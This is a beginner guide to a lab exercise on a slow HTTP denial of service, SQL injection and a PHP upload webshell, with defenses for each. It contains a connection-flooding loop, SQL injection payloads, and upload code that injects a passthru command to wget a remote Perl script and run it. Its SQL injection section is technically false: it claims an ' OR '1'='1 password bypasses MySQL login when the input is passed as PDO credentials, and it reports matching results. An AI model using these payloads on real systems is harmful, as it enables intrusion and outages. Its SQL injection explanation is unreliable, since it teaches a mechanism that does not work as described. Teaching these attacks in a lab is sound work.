# 🎓 Beginner-Friendly Guide to Experiment 27: Slow HTTP DoS, SQL Injection & PHP File Upload Exploit

Welcome! This document explains **everything** happening in Experiment 27 in plain, simple English. Discover three of the most widespread web application attack techniques — exhausting a web server's connections, manipulating database queries through crafted URLs, and hiding a remote code execution backdoor inside an innocent-looking file upload!

---

## 💡 1. The Real-World Analogy (What is Happening Here?)

### Slow HTTP DoS — The Fake Customer Trick

Imagine a busy restaurant with only 10 tables (Apache's connection pool). A gang of troublemakers enters and each sits at a table, orders water, then says *"I haven't decided yet…"* They never finish ordering. They just sit there. Real customers who arrive find all tables occupied by fake customers doing nothing. The restaurant is effectively shut down — not because it was bombed, but because it was *patiently monopolized*.

**TestHTTPServerWithNoCRLF.py** is each fake customer. It starts an HTTP request but never finishes sending the required blank line. Apache keeps the table reserved, waiting. **RepeatedAttack.sh** sends in more and more fake customers until all seats are taken.

### SQL Injection — The Broken Front Door Lock

Imagine a vault that requires you to say your name and password into an intercom:
> *"I'm Alice and my password is secret123"*

The guard writes this as: `Find customer named Alice with password secret123` in a log book, then checks.

But what if an attacker says:
> *"I'm root and my password is **' OR '1'='1**"*

The guard writes: `Find customer named root with password '' OR '1'='1'` — and since `1=1` is *always true*, the log book matches every customer. The vault opens without a real password!

That's SQL injection: inserting SQL code inside what should be plain data.

### PHP Upload Exploit — The Poisoned Birthday Card

A greeting card website lets you upload an HTML birthday card. Unknown to you, before your card is stored on their server, they secretly staple a page to the front: *"When someone opens this, automatically call a phone number and run whatever program answers."*

**uploadfile.php** does exactly this: it prepends a PHP command execution block to the front of your uploaded HTML file. Whenever any user opens that file through the web, the server runs the hidden command first — in this case, downloading and executing a remote Perl script.

---

## 🔍 2. "What Thing Is What?" (Glossary of Key Terms)

| Term | What It Means in Simple Words |
| :--- | :--- |
| **HTTP/1.1** | HyperText Transfer Protocol version 1.1 — the language browsers and servers use to communicate. Every request MUST end with a blank line (`\r\n\r\n`). |
| **CRLF** | Carriage Return + Line Feed — the two characters `\r\n`. In HTTP, a *blank line* (`\r\n\r\n`) signals the end of request headers. Without it, the server keeps waiting. |
| **Apache2** | The most popular open-source web server software. Handles HTTP requests, serves files, and runs PHP scripts. |
| **Connection Pool / MaxRequestWorkers** | Apache can handle only a fixed number of simultaneous connections (default ~150). When full, all new connections are refused. |
| **Slow HTTP DoS (Slowloris)** | A type of denial-of-service attack that exhausts a server's connection pool by sending very slow, incomplete HTTP requests — without using much bandwidth. |
| **DoS** | Denial of Service — making a service unavailable to legitimate users. Unlike DDoS, DoS is done by a single attacker. |
| **`netstat`** | A command-line tool that shows current network connections and their states (ESTABLISHED, WAIT, etc.). Used by CheckNetstat.sh to monitor Apache's connection pool. |
| **ESTABLISHED state** | A TCP connection state meaning both sides are connected and the session is open. Slow HTTP connections stay ESTABLISHED indefinitely. |
| **SQL** | Structured Query Language — the language used to interact with databases. Commands like `SELECT`, `INSERT`, `WHERE` retrieve and modify data. |
| **SQL Injection** | Inserting SQL commands inside user input (like a form field or URL parameter) to manipulate the database query the server builds. |
| **PDO** | PHP Data Objects — PHP's database abstraction layer. Used in `RetrieveFromMySQL.php` to connect to MySQL. |
| **`$_GET["user"]`** | In PHP, `$_GET` holds data from URL parameters. `?user=alice` sets `$_GET["user"] = "alice"`. Using it directly in queries is dangerous. |
| **Prepared Statement** | The *safe* way to build SQL queries: query structure is defined first (`WHERE user = ?`), then user input is bound separately — so SQL commands in input are treated as plain text. |
| **`' OR '1'='1`** | A classic SQL injection payload. When injected as a password, it makes the WHERE clause `password='' OR '1'='1'` which is always true. |
| **PHP** | Hypertext Preprocessor — a server-side scripting language embedded in HTML. Files ending in `.php` are executed by the web server before being sent to the browser. |
| **`passthru()`** | A PHP function that runs a shell command and sends its raw output to the browser. Can execute *any* system command. |
| **Webshell** | A PHP (or other) script secretly placed on a web server that gives the attacker remote command execution via the browser. |
| **File Upload Vulnerability** | A flaw in a web app's file upload feature that allows uploading and executing malicious code (like a PHP webshell). |
| **`wget`** | A Linux command-line tool to download files from a URL. The webshell uses it to fetch the attacker's remote Perl script. |
| **`multipart/form-data`** | The HTTP encoding used when uploading files via a form. The file's content and metadata are bundled together in the POST body. |
| **MySQL** | An open-source relational database management system. Stores data in tables. Used here to store the `operators` table in `Manager_db`. |
| **LAMP Stack** | Linux + Apache + MySQL + PHP — a classic web server technology stack used in millions of websites. |

---

## 🏗️ 3. Lab Architecture

```text
+------------------------------------------------------------------+
|           Docker Bridge Network: lab_net (10.0.0.0/24)           |
|                                                                  |
|  +-----------------------+   HTTP Port 80  +--------------------+ |
|  |   attacker_node       |                 |   victim_node      | |
|  |   10.0.0.3            |                 |   10.0.0.8         | |
|  |                       |                 |                    | |
|  | ┌─────────────────┐   |                 | ┌────────────────┐ | |
|  | │TestHTTPServer   │──── SLOW HTTP ─────▶│ Apache2 :80    │ | |
|  | │NoCRLF.py        │                     │ PHP 8.1        │ | |
|  | │RepeatedAttack.sh│                     │ MySQL 8.0      │ | |
|  | └─────────────────┘   |                 │                │ | |
|  |                       |                 │ /var/www/html/ │ | |
|  | SQL Injection via URL──── HTTP GET ─────▶│ Retrieve*.php  │ | |
|  |                       |                 │ uploadfile.php │ | |
|  | PHP Upload via POST───── HTTP POST ─────▶│ upload/        │ | |
|  |                       |                 └────────────────┘ | |
|  +-----------------------+                 +--------------------+ |
|                                                                  |
|  Also: victim_node ── wget ──▶ attacker's remote Perl script    |
+------------------------------------------------------------------+
```

---

## ⚙️ 4. Slow HTTP DoS: Detailed Flow

### What `TestHTTPServerWithNoCRLF.py` Sends

A **complete, valid HTTP/1.1 request** looks like:
```
GET /index.html HTTP/1.1\r\n
Host: 10.0.0.8\r\n
\r\n                         ← MANDATORY blank line signals end of headers
```

**TestHTTPServerWithNoCRLF.py** sends:
```
GET / HTTP/1.1\r\n
Host: 10.0.0.8\r\n
                             ← NO blank line! Apache waits... and waits...
```

Apache's `Timeout` directive (default: 300 seconds) means it holds the connection open for up to 5 minutes waiting for the rest. The script holds it open for 200 seconds.

### `RepeatedAttack.sh` — The Flood Loop

```bash
#!/bin/bash
ITERATION=0
while true; do
    ITERATION=$((ITERATION + 1))
    echo "starting a new process at iteration: $ITERATION"
    python3 TestHTTPServerWithNoCRLF.py 10.0.0.8 / &   # background!
    sleep 0.5
done
```

Every 0.5 seconds, a new process is spawned in the background (`&`). Each holds one Apache connection. After 75 seconds, 150 connections are occupied. Apache's pool is exhausted. The server returns `503 Service Unavailable` to every new legitimate request.

### `CheckNetstat.sh` — Monitoring the Damage

```bash
#!/bin/bash
while true; do
    echo "current time: $(date +%s)"
    netstat -an | grep ':80' | grep ESTABLISHED
    sleep 5
done
```

`netstat` shows all active TCP connections. When the attack is in progress, you see 150+ lines of `ESTABLISHED` connections from `10.0.0.3` — all just sitting there doing nothing.

---

## ⚙️ 5. SQL Injection: Detailed Flow

### `RetrieveFromMySQL.php` — The Vulnerable Code

```php
<?php
// URL: ?user=alice&password=secret123
// $_GET["user"]     → "alice"
// $_GET["password"] → "secret123"

$dbh = new PDO(
    "mysql:host=localhost;dbname=Manager_db",
    $_GET["user"],     // ← Used directly as MySQL username!
    $_GET["password"]  // ← Used directly as MySQL password!
);
$sth = $dbh->query("SELECT * FROM Operator_view");
// Renders HTML table of results
?>
```

The problem: `$_GET["user"]` and `$_GET["password"]` values are passed *directly* as the MySQL username and password in the `PDO()` constructor. This means:

### Attack Scenario 1 — Password Bypass

```
URL: ?user=root&password=' OR '1'='1

MySQL sees: CONNECT as user "root" with password "' OR '1'='1"
```

In MySQL's authentication logic, when the password field contains `' OR '1'='1'`, it tricks the authentication query into evaluating `TRUE` regardless — connecting as root with any password!

### Attack Scenario 2 — Table Dump (UNION)

```
URL: ?user=root&password=' UNION SELECT table_name,2,3 FROM information_schema.tables--
```

The `UNION SELECT` appended to the password field makes MySQL combine the operator results with a query that dumps all table names from the system catalog (`information_schema`).

### The Fix — Prepared Statements

```php
// SAFE version:
$dbh = new PDO("mysql:host=localhost;dbname=Manager_db", "app_user", "app_pass");
$stmt = $dbh->prepare("SELECT * FROM Operator_view WHERE username = :user");
$stmt->bindParam(':user', $_GET["user"]);  // Input treated as DATA, not code
$stmt->execute();
```

With prepared statements, the SQL structure is sent to the database first (compiled). The user input is sent separately as a *parameter* — the database never interprets it as SQL code.

---

## ⚙️ 6. PHP File Upload Exploit: Detailed Flow

### `uploadfile.php` — The Vulnerable Upload Handler

```php
<?php
$name = $_FILES["datafile"]["name"];     // e.g., "mypage.html"
$tmp  = $_FILES["datafile"]["tmp_name"]; // temporary upload path

// Derives PHP filename from the HTML name
$phpname = basename($name, ".html") . ".php";  // → "mypage.php"
$dest = "upload/" . $phpname;

// Opens the destination for writing
$fp = fopen($dest, "w");

// ← INJECTS WEBSHELL HEADER before the user's content!
fwrite($fp, '<?php passthru("wget https://engineering.purdue.edu/kak/emailer_pl; perl emailer_pl"); ?>');

// Appends the original HTML file content below the webshell
fwrite($fp, file_get_contents($tmp));
fclose($fp);

// Creates a symlink: mypage.html → mypage.php
// So browsing mypage.html actually executes mypage.php!
symlink($dest, "upload/" . $name);
?>
```

### What Happens When the "HTML" Is Accessed

```
Browser request: GET /upload/mypage.html HTTP/1.1
                        ↓
Apache resolves symlink → mypage.php
                        ↓
PHP engine parses mypage.php
                        ↓
<?php passthru("wget https://.../emailer_pl; perl emailer_pl"); ?>
                        ↓
wget downloads emailer_pl from attacker's server
                        ↓
perl emailer_pl executes on the victim server
(could send victim's data to attacker, install backdoor, etc.)
```

The user's browser just sees HTML content (rendered below the webshell) — completely unaware that a Perl script just executed on the server!

---

## 💻 7. Code Breakdown Summary Table

| File | Role | Key Vulnerability |
| :--- | :--- | :--- |
| `TestHTTPServerWithNoCRLF.py` | Sends incomplete HTTP (no CRLF) | Exploits HTTP protocol patience |
| `RepeatedAttack.sh` | Floods Apache with slow connections | Connection pool exhaustion |
| `CheckNetstat.sh` | Monitors TCP state on victim | Detection/monitoring tool |
| `RetrieveFromMySQL.php` | SQL query with raw GET params | Missing parameterized queries |
| `uploadfile.php` | Stores uploaded file + webshell header | Missing MIME/extension validation |
| `UploadYourWebPage.html` | Upload form UI | N/A (just the UI) |

---

## 🛡️ 8. Defenses — How Each Attack Is Stopped

### Against Slow HTTP DoS

```apache
# Enable mod_reqtimeout (built into Apache2)
<IfModule mod_reqtimeout.c>
    RequestReadTimeout header=20-40,MinRate=500 body=20,MinRate=500
</IfModule>
```

This tells Apache: "If the client takes more than 40 seconds to send headers, or sends less than 500 bytes/second, close the connection." The slow HTTP attack is defeated because incomplete requests time out after 40 seconds instead of 300.

**Also:** Use Nginx or HAProxy as a front-end — they are event-driven and don't allocate a full worker thread per connection.

### Against SQL Injection

```php
// Always use prepared statements!
$stmt = $dbh->prepare("SELECT * FROM Operator_view WHERE username = ?");
$stmt->execute([$_GET["user"]]);  // Input is data, not code
```

**Also:** Use an ORM (like Laravel Eloquent or Doctrine), escape all user input, apply principle of least privilege (app user can only SELECT, not admin).

### Against PHP File Upload Exploit

```php
// 1. Validate MIME type server-side (not just client-declared)
$finfo = new finfo(FILEINFO_MIME_TYPE);
$type = $finfo->file($_FILES["datafile"]["tmp_name"]);
if (!in_array($type, ['text/html', 'image/jpeg'])) die("Rejected");

// 2. NEVER store uploads inside the webroot
$dest = "/var/uploads/" . basename($name);  // Not accessible via HTTP!

// 3. Whitelist extensions, never blacklist
$ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
if (!in_array($ext, ['jpg', 'png', 'gif', 'txt'])) die("Rejected");

// 4. Disable PHP execution in the upload folder
// In .htaccess of upload/:
//   php_flag engine off
//   Options -ExecCGI
```

---

## 📊 9. Expected Results & Verification

| Action | Command | What You Observe |
| :--- | :--- | :--- |
| **Start Apache** | `service apache2 start` | Apache listens on port 80 |
| **Single slow request** | `python3 TestHTTPServerWithNoCRLF.py 10.0.0.8 / once` | Connection stays ESTABLISHED for 200 seconds |
| **Flood attack** | `bash RepeatedAttack.sh` | netstat shows 150 ESTABLISHED connections; server returns 503 |
| **Normal SQL** | `?user=alice&password=secret123` | Alice's row returned correctly |
| **SQL injection** | `?user=root&password=' OR '1'='1` | ALL rows returned — auth bypassed! |
| **Upload HTML** | POST via `UploadYourWebPage.html` | File stored as `upload/mypage.php` with webshell header |
| **Trigger webshell** | `curl http://10.0.0.8/upload/mypage.html` | `wget` runs on server, downloads remote script |

---

## 🌟 Summary Checklist

- ✅ **Slow HTTP DoS** works by sending *incomplete* HTTP requests without the CRLF terminator, holding Apache connections open until the pool is exhausted
- ✅ **`RepeatedAttack.sh`** automates the flood by spawning hundreds of background attacker processes
- ✅ **SQL Injection** works when user input is used directly in database queries — `' OR '1'='1` bypasses password checks
- ✅ **Prepared statements** completely prevent SQL injection by separating query structure from data
- ✅ **PHP file upload exploit** works when uploaded files are stored in the webroot and their content isn't validated — a PHP webshell prefix turns any upload into a backdoor
- ✅ These three attacks correspond to **OWASP Top 10** vulnerabilities that affect millions of real websites every year
- ✅ Countermeasures exist: `mod_reqtimeout` for Slow HTTP, prepared statements for SQLi, upload restrictions and webroot segregation for file upload exploits
